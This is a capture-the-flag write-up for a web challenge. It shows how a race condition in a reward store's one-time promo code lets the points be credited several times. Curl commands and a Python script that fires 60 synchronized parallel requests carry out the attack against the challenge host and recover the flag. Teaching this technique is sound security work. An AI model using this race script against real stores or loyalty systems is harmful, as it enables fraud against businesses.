---
title: "Northwind's Rewards"
ctf: "T3rmin$tord CTF 2026"
date: 2026-12-04
category: web
difficulty: easy
points: 200
flag_format: "t3rm26{...}"
author: "novacreme"
---

# Northwind's Rewards

Northwind's reward store grants a one-time welcome promo (`WELCOME2026`, +1000 points), but the "already redeemed" check and the points credit are not atomic. Firing many promo submissions at once with the same session lets the same code credit points more than once; a few extra redemptions take the account from the default 2000 points to the 10000 needed for the Platinum Mystery Reward.

## Recon

The landing page is a Flask/gunicorn app at
`http://51.21.161.249:3004/`. A newly issued `sid` cookie starts with 2000
points, and the premium reward costs 10000:

```bash
curl -s -c cj.txt http://51.21.161.249:3004/
```

The only state-changing routes are `POST /promo`, `POST /checkout`, plus a
state-resetting `GET /reset`.

Guessing around the promo form finds the welcome code:

```bash
curl -s -b cj.txt -c cj.txt -X POST \
  -d 'code=WELCOME2026' http://51.21.161.249:3004/promo
```

```text
Promo applied. 1000 points added.
```

Repeating it sequentially is correctly rejected:

```text
You've already redeemed this promo code.
```

So the promo is tracked per session — but the check is racy.

## Racing the promo redemption

I sent a burst of simultaneous requests with the same `sid`. Many passed the "already redeemed" check before the first one recorded the redemption, and each successful one added 1000 points.

The request count in the burst is not important: 60 parallel `POST /promo` requests produced 8 successes (`2000 + 8 * 1000 = 10000`), with the rest returning `409`.

```python
import concurrent.futures, re, threading, requests

BASE = "http://51.21.161.249:3004"
s = requests.Session()
s.get(BASE)
sid = s.cookies.get("sid")
N = 60
barrier = threading.Barrier(N)

def redeem(_):
    barrier.wait()
    r = requests.post(BASE + "/promo",
                      data={"code": "WELCOME2026"},
                      headers={"Cookie": f"sid={sid}"})
    return r.status_code

with concurrent.futures.ThreadPoolExecutor(max_workers=N) as ex:
    results = list(ex.map(redeem, range(N)))

print(results.count(600), "successful redemptions")
```

The successful response uses the app's non-standard status `600`, while duplicates return `409`.

## Claiming the Platinum reward

With 10000 points on the session:

```bash
curl -s -b cj.txt -X POST \
  -d 'item=platinum' http://51.21.161.249:3004/checkout
```

The reward page returns the redemption code:

```text
✓ Reward unlocked: Platinum Mystery Reward
Keep this redemption code safe — it's your proof of reward.
t3rm26{r4c3_c0nd1t10ns_sp3nd_1t_tw1c3}
10000 points redeemed · 0 points remaining
```

## What I took from it

- Sequential replay was correctly rejected — the race only appeared with a barrier and 60 parallel requests.
- The app used status 600 for success and 409 for duplicates; counting the 600s told me exactly how many points I had.

## Flag

```text
t3rm26{r4c3_c0nd1t10ns_sp3nd_1t_tw1c3}
```
